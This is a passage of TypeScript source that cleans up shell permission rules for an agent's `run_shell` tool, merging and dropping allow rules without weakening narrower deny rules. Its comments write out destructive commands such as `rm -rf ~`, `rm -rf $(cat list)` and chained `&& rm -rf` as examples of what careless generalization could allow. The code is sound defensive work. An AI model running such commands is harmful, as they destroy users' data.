 * matches, see {@link shellAllowMatches}), so the rule can no longer match anything.
 */
function isDeadShellPattern(match: string): boolean {
  const m = match.trim()
  return DEAD_SHELL_FRAGMENT.test(m) || (m !== '' && stripShellScaffolding(m) === '') || endsInLoneBackslash(match)
}

/**
 * Rewrite a permission-rule list into an equivalent-but-tidier one, backing the
 * Settings panel's "Clean up rules" action. It:
 *
 * - Re-runs each `run_shell` ALLOW rule through {@link shellRulePatterns}, collapsing a
 *   pile of exact, `cd`-prefixed commands onto a handful of generalized prefixes —
 *   EXCEPT a rule is left exactly as-is when any generalization of it would newly cover
 *   an existing deny rule, so a narrower deny is never silently shadowed.
 * - Leaves a `run_shell` allow as it is when it splits into more than one sub-command:
 *   one that chains commands (`git status && rm -rf x`), or one a command or process
 *   substitution comes out of (`rm -rf $(cat list)`, even `$(git status)`). Split up, it
 *   would allow each piece on its own, which no one approved: `rm -rf x` alone, or
 *   `cat list` and the prefix `rm -rf`, which covers `rm -rf ~`. A `cd` into the
 *   workspace is no piece (the matcher skips it), so `cd /r && npm install foo` still
 *   becomes `npm install`, while `cd - && npm install foo` stays whole. Such a rule is
 *   split only when, for each piece, another shell allow already allows all of it and
 *   either comes first or no deny/ask overlaps the piece, so splitting allows nothing
 *   new (and the pieces mostly go as redundant). For a prefix piece that takes a plain
 *   prefix allow it extends: an exact rule or a glob can match the piece's text and
 *   still miss its extensions.
 * - Drops any allow rule already covered by an earlier kept allow rule, and any exact
 *   duplicate — preserving order, so the order of allow and ask rules keeps its meaning.
 * - Drops a `run_shell` allow covered by a LATER, broader allow (`ls -la "dir"` before
 *   `ls -la`) when no deny/ask rule overlaps it, since nothing between the two can then
 *   change its verdict.
 * - Drops dead `run_shell` fragments an older splitter minted by cutting `2>&1` at the
 *   `&`: a pattern ending in a dangling redirect (`… 2>`, which no real command matches)
 *   and a bare fd number (`1`, not a command). Also drops rules that are pure shell
 *   scaffolding (`done`, `fi`, `for f`), and re-generalizes keyword-prefixed ones
 *   (`do wc` becomes `wc`), since segments are matched with that scaffolding stripped.
 * - Keeps every `exact` rule exact (it is never re-generalized), and never treats one
 *   as covering a broader rule: an exact `src` allows only `src`, so a later glob or
 *   prefix `src` allow is not redundant after it.
 * - Saves a sub-command it pulls out of a `run_shell` allow exact when it holds `*`,
 *   as "Always allow" does (see {@link shellAllowRule}): `cd /r && rm *` becomes an
 *   exact `rm *`, not a glob that allows `rm -rf ~`. A rule that is already its own
 *   pattern (`rm *`, `git *`) is left as it is: nothing records whether "Always allow"
 *   saved it or the user typed it as a glob on purpose, and the two read the same.
 *
 * The one broadening is the generalization itself: a lone sub-command becomes the
 * prefix "Always allow" would save for it (`git status -s` becomes `git status`).
 * Beyond that, every change drops an allow or splits one into pieces the rules already
 * allow, so the result never allows a command the input didn't. Deny/ask rules and
 * non-shell rules are preserved verbatim (only exact dedupe applies). Pure and
 * order-stable, so the caller can diff old vs new before saving.
 */
export function cleanupPermissionRules(rules: PermissionRule[]): PermissionRule[] {
  const overlapsAny = (gates: PermissionRule[], pattern: string): boolean =>
    gates.some((d) => {
      if (d.tool && d.tool !== '*' && d.tool !== 'run_shell') return false
      const deny = (d.match ?? '').trim()
      if (!deny) return false
      // A generalized allow covers `pattern` AND `pattern <args…>`. Keep the rule exact
      // if a deny's command-set overlaps EITHER, so broadening an allow can never open a
      // hole a narrower deny was guarding. A one-directional literal test (does the
      // allow-prefix match the deny's text) misses wildcard denies like `* --force*`,
      // which overlap the prefix `git push` only on the extended `git push --force …`.
      return globsIntersect(deny, pattern) || globsIntersect(deny, `${pattern} *`)
    })
  const denies = rules.filter((r) => r.action === 'deny')
  const gates = rules.filter((r) => r.action !== 'allow')
  const wouldShadowDeny = (pattern: string): boolean => overlapsAny(denies, pattern)
  const isShellAllow = (r: PermissionRule): boolean => r.action === 'allow' && r.tool === 'run_shell'
  // Whether one shell allow other than rules[at] already allows every command `e` does.
  // A prefix `e` needs a plain prefix allow it extends: an exact rule or a glob can match
  // its text and still miss `e <args…>`. That allow must come first, or no deny/ask may
  // overlap `e`: put in rules[at]'s place, `e` would answer before a gate that sat
  // between the two.
  const grantedElsewhere = (e: PermissionRule, at: number): boolean => {
    const m = e.match ?? ''
    return rules.some(
      (o, j) =>
        j !== at &&
        isShellAllow(o) &&
        (e.exact || (!o.exact && !holdsShellStar(o.match ?? '') && !holdsShellStar(m))) &&
        alreadyAllowedAsRule([o], 'run_shell', m) &&
        (j < at || !overlapsAny(gates, m))
    )
  }
  const out: PermissionRule[] = []
  const seen = new Set<string>()
  // NUL separates the fields because it cannot appear in any of them. Write it as an
  // escape, never as a raw byte: a literal NUL makes grep and ripgrep treat the whole
  // file as binary and skip it.
  const key = (r: PermissionRule): string =>
    `${r.action}\u0000${r.tool}\u0000${r.match}\u0000${r.exact ? 'exact' : ''}`
  for (const [i, r] of rules.entries()) {
    if (isShellAllow(r) && isDeadShellPattern(r.match ?? '')) continue
    let expanded: PermissionRule[] = [r]
    if (isShellAllow(r) && !r.exact) {
      const entries = shellRuleEntries(r.match ?? '')
      const pats = entries.map((e) => e.match)
      const own = shellRuleText(r.match ?? '')
      const pieces = entries.map((e) =>
        e.match === own ? { ...r, match: e.match } : { ...r, ...shellAllowRule(e.match, e.exact) }
      )
      // Saved apart, the commands a chain runs, or a substitution's body and the command
      // it was lifted out of, would each be allowed on their own.
      const splits = pats.length > 1 || SHELL_SUBSTITUTION_OPENER.test(joinLineContinuations(r.match ?? ''))
      // Keep the rule as it is if generalizing it could shadow a narrower deny, or if it
      // splits into pieces the other rules don't already allow.
      const keep = pats.some(wouldShadowDeny) || (splits && !pieces.every((e) => grantedElsewhere(e, i)))
      expanded = keep ? [r] : pieces
    }
    for (const e of expanded) {
      if (seen.has(key(e))) continue
      // The coverage test matches e's pattern as one subject, which only proves an
      // exact rule redundant: a broader e also covers what lies past that subject.
      const priorAllows = out.filter((x) => x.action === 'allow' && (e.exact || !x.exact))
      if (e.action === 'allow' && alreadyAllowedAsRule(priorAllows, e.tool, e.match ?? '')) continue
      seen.add(key(e))
      out.push(e)
    }
  }
  // The pass above only sees EARLIER rules, so `ls -la "dir"` saved before `ls -la`
  // survives it. Drop such a rule when a remaining allow covers both the pattern and its
  // extensions (it was a prefix rule) and no deny/ask overlaps it. Globs are left alone:
  // two probe strings can't prove one glob covers another.
  const kept = [...out]
  for (const r of out) {
    if (!isShellAllow(r)) continue
    const m = trimShellBlanks(r.match ?? '')
    if (!m || /[*?[]/.test(m) || overlapsAny(gates, m)) continue
    const covered = kept.some(
      (o) =>
        o !== r &&
        isShellAllow(o) &&
        alreadyAllowedAsRule([o], 'run_shell', m) &&
        alreadyAllowedAsRule([o], 'run_shell', `${m} x`)
    )
    if (covered) kept.splice(kept.indexOf(r), 1)
  }
  return kept
}
